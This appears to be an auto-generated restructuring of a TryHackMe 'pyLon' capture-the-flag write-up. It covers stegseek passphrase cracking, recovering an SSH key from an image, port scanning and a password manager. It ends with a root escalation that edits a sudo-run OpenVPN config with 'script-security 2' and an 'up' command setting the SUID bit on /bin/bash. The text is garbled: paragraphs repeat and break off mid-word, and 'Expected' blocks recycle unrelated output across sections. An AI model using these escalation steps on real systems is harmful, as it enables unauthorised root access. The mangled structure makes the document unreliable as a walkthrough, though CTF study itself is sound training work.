# pyLon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6628A3FD459EB35C`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/pyLon/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/pyLon/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: steganography

**Category:** `steganography`
**Subcategory:** `metadata_analysis`
**Platform:** TryHackMe
**Difficulty:** 

## Description

In this task, we can download a file: It's an image file. Let's open it: A dog. Let's try to use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Nice! No idea what it is. I also wanna use exiftool to view the metadata of the image file: The Subject is interesting: https://gchq.github.io/CyberChef/#recipe=To_Hex('None',0)To_Base85('!-u',false) It's referring to CyberChef, and the recipe is To Hex -> To Base85: Let's decode the pepper.jpg.out with that recipe: Hmm... We can also try to base64 decode that: Oh! It's a gzip file! Let's decompress it: Now it's a tar archive file. We can use tar to extract it: Found a SSH private key! We need to change the file permission to only allow our current user: (This is how private SSH key works.)

## Concept

In this task, we can download a file: It's an image file. Let's open it: A dog. Let's try to use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Nice! No idea what it is. I also wanna use exiftool to view the metadata of the image file: The Subject is interesting: https://gchq.github.io/CyberChef/#recipe=To_Hex('None',0)To_Base85('!-u',false) It's referring to CyberChef, and the recipe is To Hex -> To Base85: Let's decode the pepper.jpg.out with that recipe: Hmm... We can also try to base64 decode that: Oh! It's a gzip file! Let's decompress it: Now it's a tar archive file. We can use tar to extract it: Found a SSH private key! We need to change the file permission to only allow our current user: (This is how private SSH key works.)

## Objective

Reproduce the documented solution for pyLon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 1 - Recon
- Task 1 - Recon (command 2)
- Task 1 - Recon (command 3)
- Service Enumeration

## Tools

wget, python, file, exiftool, steghide, john, openssl, cyberchef, git

## Phases

### recon: Task 1 - Recon

In this task, we can download a file: It's an image file. Let's open it: A dog. Let's try to use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Nice! No idea what it is. I also wanna use exiftool to view the metadata of the image file: The Subject is interesting: https://gchq.github.io/CyberChef/#recipe=To_Hex('None',0)To_Base85('!-u',false) It's referring to CyberChef, and the recipe is To Hex -> To Base85: Let's decode the pepper.jpg.out with tha

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# steghide extract -sf pepper.jpg        
Enter passphrase: 
steghide: could not extract any data with that passphrase!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# file pepper.jpg   
pepper.jpg: JPEG image data, baseline, precision 8, 2551x1913, components 3
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# eog pepper.jpg
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# stegseek --crack pepper.jpg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "{Redacted}"
[i] Original filename: "lone".
[i] Extracting to "pepper.jpg.out".
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# mv pepper.jpg.out lone

┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# cat lone 
H4sIAAAAAAAAA+3Vya6zyBUA4H/NU9w9ilxMBha9KObZDMY2bCIGG2MmMw9P39c3idRZtJJNK4rE
J6FT0imkoupQp2zq+9/z9NdfCXyjafoTMZoCf4wfBEnQvzASAJKkAX7EfgEMo2jw6wv8pav6p7Ef
ou7r69e7aVKQ/fm8/5T/P/W3D06UVevrZIuW5ylftqte4Fn80sXgJ4vEBFfGtbVFPNaFt2JIXyL8
4GRqiiv/MxTjih1DB/4L93mk+TNMtwTPhqRGrOdPav5++TPRESFJ1ZenOJwJutdri7sq+CXob/EL
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# tar -xf lone_decoded
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# cat lone_id 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
{Redacted}
43kcLdLe8Jv/ETfTAAAAC3B5bG9uQHB5bG9uAQIDBAUGBw==
-

### recon: Task 1 - Recon (command 2)

In this task, we can download a file: It's an image file. Let's open it: A dog. Let's try to use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Nice! No idea what it is. I also wanna use exiftool to view the metadata of the image file: The Subject is interesting: https://gchq.github.io/CyberChef/#recipe=To_Hex('None',0)To_Base85('!-u',false) It's referring to CyberChef, and the recipe is To Hex -> To Base85: Let's decode the pepper.jpg.out with tha

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# exiftool pepper.jpg
ExifTool Version Number         : 12.52
File Name                       : pepper.jpg
Directory                       : .
File Size                       : 390 kB
File Modification Date/Time     : 2023:01:10 01:25:33-05:00
File Access Date/Time           : 2023:01:10 01:26:28-05:00
File Inode Change Date/Time     : 2023:01:10 01:26:24-05:00
File Permissions                : -rw-r--r--
File Type                       : JPEG
File Type Extension             : jpg
MIME Type                       : image/jpeg
XMP Toolkit                     : Image::ExifTool 12.16
Subject                         : https://gchq.github.io/CyberChef/#recipe=To_Hex('None',0)To_Base85('!-u',false)
Image Width                     : 2551
Image Height                    : 1913
Encoding Process                : Baseline DCT, Huffman coding
Bits Per Sample                 : 8
Color Components                : 3
Y Cb Cr Sub Sampling

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# file pepper.jpg   
pepper.jpg: JPEG image data, baseline, precision 8, 2551x1913, components 3
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# eog pepper.jpg
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# stegseek --crack pepper.jpg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "{Redacted}"
[i] Original filename: "lone".
[i] Extracting to "pepper.jpg.out".
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# mv pepper.jpg.out lone

┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# cat lone 
H4sIAAAAAAAAA+3Vya6zyBUA4H/NU9w9ilxMBha9KObZDMY2bCIGG2MmMw9P39c3idRZtJJNK4rE
J6FT0imkoupQp2zq+9/z9NdfCXyjafoTMZoCf4wfBEnQvzASAJKkAX7EfgEMo2jw6wv8pav6p7Ef
ou7r69e7aVKQ/fm8/5T/P/W3D06UVevrZIuW5ylftqte4Fn80sXgJ4vEBFfGtbVFPNaFt2JIXyL8
4GRqiiv/MxTjih1DB/4L93mk+TNMtwTPhqRGrOdPav5++TPRESFJ1ZenOJwJutdri7sq+CXob/EL
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# tar -xf lone_decoded
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# cat lone_id 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
{Redacted}
43kcLdLe8Jv/ETfTAAAAC3B5bG9uQHB5bG9uAQIDBAUGBw==
-

### recon: Task 1 - Recon (command 3)

In this task, we can download a file: It's an image file. Let's open it: A dog. Let's try to use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Nice! No idea what it is. I also wanna use exiftool to view the metadata of the image file: The Subject is interesting: https://gchq.github.io/CyberChef/#recipe=To_Hex('None',0)To_Base85('!-u',false) It's referring to CyberChef, and the recipe is To Hex -> To Base85: Let's decode the pepper.jpg.out with tha

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# base64 -d lone > lone_decoded
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# file lone_decoded 
lone_decoded: gzip compressed data, from Unix, original size modulo 2^32 10240

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# file pepper.jpg   
pepper.jpg: JPEG image data, baseline, precision 8, 2551x1913, components 3
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# eog pepper.jpg
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# stegseek --crack pepper.jpg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "{Redacted}"
[i] Original filename: "lone".
[i] Extracting to "pepper.jpg.out".
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# mv pepper.jpg.out lone

┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# cat lone 
H4sIAAAAAAAAA+3Vya6zyBUA4H/NU9w9ilxMBha9KObZDMY2bCIGG2MmMw9P39c3idRZtJJNK4rE
J6FT0imkoupQp2zq+9/z9NdfCXyjafoTMZoCf4wfBEnQvzASAJKkAX7EfgEMo2jw6wv8pav6p7Ef
ou7r69e7aVKQ/fm8/5T/P/W3D06UVevrZIuW5ylftqte4Fn80sXgJ4vEBFfGtbVFPNaFt2JIXyL8
4GRqiiv/MxTjih1DB/4L93mk+TNMtwTPhqRGrOdPav5++TPRESFJ1ZenOJwJutdri7sq+CXob/EL
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# tar -xf lone_decoded
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# cat lone_id 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
{Redacted}
43kcLdLe8Jv/ETfTAAAAC3B5bG9uQHB5bG9uAQIDBAUGBw==
-

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 222 | OpenSSH 8.4

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# export RHOSTS={target_ip} 
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT    STATE SERVICE REASON         VERSION
22/tcp  open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 129fae2df8af04bc8d6e2d5566a8b755 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC48TQ2bNsfSzCnjiLLFrhPxsQFtcf4tlGCuD9FFnqSRngeiwGx5OYXmVpTmZ3oQBlg09xQZHhOx0HG1w9wQTeGNfrJ3HbI7Ne4gzCXeNacwNrPwa9kQ4Jhe90rXUGbsnjwrSTXSe/j2vEIDOPo+nlP7HJZBMvzPR8YohRxpn/zmA+1/yldVDueib64A3bwaKZ/bjFs8PvY4kRCwaFF3j0vhHT5bteQWqllpJXOYMe/kXiHa8pZoSamp+fNQm7lxIpXZhcw13cXWauVftAMloIfuOJQnOxmexbCbC0D0LTj/W1KdYIXcw9+4HdNn+R0wFFgOWfL49ImnGeZvIz+/KV7
|   256 ce65ebce9f3f57166a79459dd3d2ebf2 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHN

### analysis: SSH on Port 22

Since we have user lone's private SSH key, we can try to SSH into user lone: Not this port.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# ssh -i lone_id lone@$RHOSTS       
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:a4J2LwSwZl59RFhvrfKuRiFGA2RDy+i9GN/nNgd2b44.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
lone@{target_ip}'s password: 
<REDACTED_SECRET> denied, please try again.

### analysis: SSH on Port 222

Encryption key? Maybe that's the passphrase that we've cracked in stegseek? Nope.

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# ssh -i lone_id lone@$RHOSTS -p 222
[...]
                  /               
      __         /       __    __
    /   ) /   / /      /   ) /   )
   /___/ (___/ /____/ (___/ /   /
  /         /                     
 /      (_ /  pyLon Password Manager
                   by LeonM

[*] Encryption key exists in database.

Enter your encryption key:
...
[!] Invalid encryption key.
Try again?
(Y)es or (N)o:

### exploitation: Initial Foothold

Cool. Let's take a step back. We've found the pepper.jpg passphrase, and a CyberChef link. Maybe we need to encode that passphrase? Nice! In here, we can: 1. Decrypt a password 2. Create new password 3. Delete a password 4. Search passwords Let's try to decrypt a password: Now, we can decrypt 2 passwords. Let's decrypt them: Nice! We found flag 1 and lone's password! We now can try to SSH into port 22: I'm user lone! user1.txt:

Documented artifact:
Select a password [C] to cancel: 1

    Password for pylon.thm

        Username = lone
        Password = <REDACTED_SECRET>            

Press ENTER to continue.

Select a password [C] to cancel: 2

    Password for FLAG 1

        Username = FLAG 1
        Password = <REDACTED_SECRET>            

Press ENTER to continue.

**Expected:** Enter your encryption key: 
[*] Encryption key correct.
[*] Initialization complete.
...
/               
      __         /       __    __
    /   ) /   / /      /   ) /   )
   /___/ (___/ /____/ (___/ /   /
  /         /                     
 /      (_ /  pyLon Password Manager
                   by LeonM

  
        [1] Decrypt a password.
        [2] Create new password.
        [3] Delete a password.
        [4] Search passwords.
        

Select an option [Q] to Quit:
...
Select an option [Q] to Quit: 1

         SITE                        USERNAME
 [1]     pylon.thm                   lone                        
 [2]     FLAG 1                      FLAG 1                      

Select a password [C] to cancel:
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# ssh lone@$RHOSTS        
lone@{target_ip}'s password: 
<REDACTED_SECRET> to
                   /
       __         /       __    __
     /   ) /   / /      /   ) /   )
    /___/ (___/ /____/ (___/ /   /
   /         /
  /      (_ /       by LeonM

Last login: Tue Jan 10 07:03:50 2023 from {target_ip}
lone@pylon:~$ whoami;hostname;id;ip a
lone
pylon
uid=1002(lone) gid=1002(lone) groups=1002(lone)
1: lo:  mtu 65

### exploitation: Initial Foothold (command 2)

Cool. Let's take a step back. We've found the pepper.jpg passphrase, and a CyberChef link. Maybe we need to encode that passphrase? Nice! In here, we can: 1. Decrypt a password 2. Create new password 3. Delete a password 4. Search passwords Let's try to decrypt a password: Now, we can decrypt 2 passwords. Let's decrypt them: Nice! We found flag 1 and lone's password! We now can try to SSH into port 22: I'm user lone! user1.txt:

Documented artifact:
lone@pylon:~$ cat /home/lone/user1.txt
<REDACTED_FLAG>

**Expected:** Enter your encryption key: 
[*] Encryption key correct.
[*] Initialization complete.
...
/               
      __         /       __    __
    /   ) /   / /      /   ) /   )
   /___/ (___/ /____/ (___/ /   /
  /         /                     
 /      (_ /  pyLon Password Manager
                   by LeonM

  
        [1] Decrypt a password.
        [2] Create new password.
        [3] Delete a password.
        [4] Search passwords.
        

Select an option [Q] to Quit:
...
Select an option [Q] to Quit: 1

         SITE                        USERNAME
 [1]     pylon.thm                   lone                        
 [2]     FLAG 1                      FLAG 1                      

Select a password [C] to cancel:
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/pyLon]
└─# ssh lone@$RHOSTS        
lone@{target_ip}'s password: 
<REDACTED_SECRET> to
                   /
       __         /       __    __
     /   ) /   / /      /   ) /   )
    /___/ (___/ /____/ (___/ /   /
   /         /
  /      (_ /       by LeonM

Last login: Tue Jan 10 07:03:50 2023 from {target_ip}
lone@pylon:~$ whoami;hostname;id;ip a
lone
pylon
uid=1002(lone) gid=1002(lone) groups=1002(lone)
1: lo:  mtu 65

### analysis: lone to pood

Let's do some basic enumerations! System users: Found system user: lone, pood, pylon Sudo permission: User lone can run /usr/sbin/openvpn /opt/openvpn/client.ovpn as root. Kernel version: User lone home directory: .gitconfig: note_from_pood.gpg: An encrypted GPG file. pylon/: Let's view it's git commit logs! Let's checkout the first commit: We now found a SQLite database file! Let's transfer that file to our attacker machine: The pwCheck table has a hashed value: It's a SHA-512 hash! Let's crack

Documented artifact:
lone@pylon:~$ cd pylon/
lone@pylon:~/pylon$ git log
commit 73ba9ed2eec34a1626940f57c9a3145f5bdfd452 (HEAD, master)
Author: lone 
Date:   Sat Jan 30 02:55:46 2021 +0000

    actual release! whoops

commit 64d8bbfd991127aa8884c15184356a1d7b0b4d1a
Author: lone 
Date:   Sat Jan 30 02:54:00 2021 +0000

    Release version!

commit cfc14d599b9b3cf24f909f66b5123ee0bbccc8da
Author: lone 
Date:   Sat Jan 30 02:47:00 2021 +0000

    Initial commit!

**Expected:** lone@pylon:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
pylon:x:1000:1000:pylon:/home/pylon:/bin/bash
pood:x:1001:1001:poo D,,,:/home/pood:/bin/bash
lone:x:1002:1002:lon E,,,:/home/lone:/bin/bash

lone@pylon:~$ ls -lah /home
total 20K
drwxr-xr-x  5 root  root  4.0K Jan 30  2021 .
drwxr-xr-x 24 root  root  4.0K Mar 30  2021 ..
drwxr-x---  6 lone  lone  4.0K Jan 30  2021 lone
drwxr-x---  5 pood  pood  4.0K Jan 30  2021 pood
drwxr-x---  5 pylon pylon 4.0K Mar 30  2021 pylon
...
lone@pylon:~$ sudo -l
[sudo] password for lone: 
Matching Defaults entries for lone on pylon:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User lone may run the following commands on pylon:
    (root) /usr/sbin/openvpn /opt/openvpn/client.ovpn
...
lone@pylon:~$ uname -a;cat /etc/issue
Linux pylon 4.15.0-140-generic #144-Ubuntu SMP Fri Mar 19 14:12:35 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux
Ubuntu 18.04.5 LTS \n \l
...
lone@pylon:~$ ls -lah
total 48K
drwxr-x--- 6 lone lone 4.0K Jan 30  2021 .
drwxr-xr-x 5 root root 4.0K Jan 30  2021 ..
lrwxrwxrwx 1 lone lone    9 Jan 30  2021 .bash_history -> /dev/null
-rw-r--r

### analysis: lone to pood (command 2)

Let's do some basic enumerations! System users: Found system user: lone, pood, pylon Sudo permission: User lone can run /usr/sbin/openvpn /opt/openvpn/client.ovpn as root. Kernel version: User lone home directory: .gitconfig: note_from_pood.gpg: An encrypted GPG file. pylon/: Let's view it's git commit logs! Let's checkout the first commit: We now found a SQLite database file! Let's transfer that file to our attacker machine: The pwCheck table has a hashed value: It's a SHA-512 hash! Let's crack

Documented artifact:
lone@pylon:~$ gpg -d note_from_pood.gpg

┌────────────────────────────────────────────────────────────────┐
│ Please enter the passphrase to unlock the OpenPGP secret key:  │
│ "lon E "                                       │
│ 3072-bit RSA key, ID D83FA5A7160FFE57,                         │
│ created 2021-01-27 (main key ID EA097FFFA0996DAA).             │
│                                                                │
│                                                                │
│ Passphrase: ****************__________________________________ │
│                                                                │
│                                                    │
└────────────────────────────────────────────────────────────────┘

**Expected:** lone@pylon:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
pylon:x:1000:1000:pylon:/home/pylon:/bin/bash
pood:x:1001:1001:poo D,,,:/home/pood:/bin/bash
lone:x:1002:1002:lon E,,,:/home/lone:/bin/bash

lone@pylon:~$ ls -lah /home
total 20K
drwxr-xr-x  5 root  root  4.0K Jan 30  2021 .
drwxr-xr-x 24 root  root  4.0K Mar 30  2021 ..
drwxr-x---  6 lone  lone  4.0K Jan 30  2021 lone
drwxr-x---  5 pood  pood  4.0K Jan 30  2021 pood
drwxr-x---  5 pylon pylon 4.0K Mar 30  2021 pylon
...
lone@pylon:~$ sudo -l
[sudo] password for lone: 
Matching Defaults entries for lone on pylon:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User lone may run the following commands on pylon:
    (root) /usr/sbin/openvpn /opt/openvpn/client.ovpn
...
lone@pylon:~$ uname -a;cat /etc/issue
Linux pylon 4.15.0-140-generic #144-Ubuntu SMP Fri Mar 19 14:12:35 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux
Ubuntu 18.04.5 LTS \n \l
...
lone@pylon:~$ ls -lah
total 48K
drwxr-x--- 6 lone lone 4.0K Jan 30  2021 .
drwxr-xr-x 5 root root 4.0K Jan 30  2021 ..
lrwxrwxrwx 1 lone lone    9 Jan 30  2021 .bash_history -> /dev/null
-rw-r--r

### analysis: lone to pood (command 3)

Let's do some basic enumerations! System users: Found system user: lone, pood, pylon Sudo permission: User lone can run /usr/sbin/openvpn /opt/openvpn/client.ovpn as root. Kernel version: User lone home directory: .gitconfig: note_from_pood.gpg: An encrypted GPG file. pylon/: Let's view it's git commit logs! Let's checkout the first commit: We now found a SQLite database file! Let's transfer that file to our attacker machine: The pwCheck table has a hashed value: It's a SHA-512 hash! Let's crack

Documented artifact:
lone@pylon:~$ gpg -d note_from_pood.gpg 
gpg: encrypted with 3072-bit RSA key, ID D83FA5A7160FFE57, created 2021-01-27
      "lon E "
Hi Lone,

Can you please fix the openvpn config?

It's not behaving itself again.

oh, by the way, my password is {Redacted}

Thanks again.

**Expected:** lone@pylon:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
pylon:x:1000:1000:pylon:/home/pylon:/bin/bash
pood:x:1001:1001:poo D,,,:/home/pood:/bin/bash
lone:x:1002:1002:lon E,,,:/home/lone:/bin/bash

lone@pylon:~$ ls -lah /home
total 20K
drwxr-xr-x  5 root  root  4.0K Jan 30  2021 .
drwxr-xr-x 24 root  root  4.0K Mar 30  2021 ..
drwxr-x---  6 lone  lone  4.0K Jan 30  2021 lone
drwxr-x---  5 pood  pood  4.0K Jan 30  2021 pood
drwxr-x---  5 pylon pylon 4.0K Mar 30  2021 pylon
...
lone@pylon:~$ sudo -l
[sudo] password for lone: 
Matching Defaults entries for lone on pylon:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User lone may run the following commands on pylon:
    (root) /usr/sbin/openvpn /opt/openvpn/client.ovpn
...
lone@pylon:~$ uname -a;cat /etc/issue
Linux pylon 4.15.0-140-generic #144-Ubuntu SMP Fri Mar 19 14:12:35 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux
Ubuntu 18.04.5 LTS \n \l
...
lone@pylon:~$ ls -lah
total 48K
drwxr-x--- 6 lone lone 4.0K Jan 30  2021 .
drwxr-xr-x 5 root root 4.0K Jan 30  2021 ..
lrwxrwxrwx 1 lone lone    9 Jan 30  2021 .bash_history -> /dev/null
-rw-r--r

### analysis: pood to root

Sudo permission: As you can see, user pood can run sudoedit /opt/openvpn/client.ovpn as root! By combining user lone and pood's sudo permission, we can escalate to root! But first, let's view the config file: As you can see, the config file is connecting to localhost on port 1194. Now, according to a Medium post that I've found, we can escalate to root by modifying the config file: Let's modify the config file! In here, the script-security 2 is to enable user-defined scripts. Then, the up comman

Documented artifact:
lone@pylon:~$ sudo /usr/sbin/openvpn /opt/openvpn/client.ovpn
Tue Jan 10 07:46:34 2023 OpenVPN 2.4.4 x86_64-pc-linux-gnu [SSL (OpenSSL)] [LZO] [LZ4] [EPOLL] [PKCS11] [MH/PKTINFO] [AEAD] built on May 14 2019
Tue Jan 10 07:46:34 2023 library versions: OpenSSL 1.1.1  11 Sep 2018, LZO 2.08
Tue Jan 10 07:46:34 2023 NOTE: the current --script-security setting may allow this configuration to call user-defined scripts
Tue Jan 10 07:46:34 2023 TCP/UDP: Preserving recently used remote address: [AF_INET]127.0.0.1:1194
Tue Jan 10 07:46:34 2023 UDP link local: (not bound)
Tue Jan 10 07:46:34 2023 UDP link remote: [AF_INET]127.0.0.1:1194
Tue Jan 10 07:46:34 2023 [server] Peer Connection Initiated with [AF_INET]127.0.0.1:1194
Tue Jan 10 07:46:35 2023 TUN/TAP device tun1 opened
Tue Jan 10 07:46:35 2023 do_ifconfig, tt->did_ifconfig_ipv6_setup=0
Tue Jan 10 07:46:35 2023 /sbin/ip link set dev tun1 up mtu 1500
Tue Jan 10 07:46:35 2023 /sbin/ip addr add dev tun1 local {target_ip} pe

**Expected:** pood@pylon:/home/lone$ sudo -l
[sudo] password for pood: 
Matching Defaults entries for pood on pylon:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User pood may run the following commands on pylon:
    (root) sudoedit /opt/openvpn/client.ovpn
...
pood@pylon:/home/lone$ sudoedit /opt/openvpn/client.ovpn

client
dev tun
proto udp
remote 127.0.0.1 1194
resolv-retry infinite
nobind
persist-key
persist-tun
remote-cert-tls server
cipher AES-256-CBC

-----BEGIN CERTIFICATE-----
[...]
...
pood@pylon:/home/lone$ sudoedit /opt/openvpn/client.ovpn
...
client
dev tun
script-security 2
up "/bin/chmod +s /bin/bash"
proto udp
[...]
...
lone@pylon:~$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash
...
lone@pylon:~$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
pylon
uid=1002(lone) gid=1002(lone) euid=0(root) egid=0(root) groups=0(root),1002(lone)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/pyLon/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/pyLon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
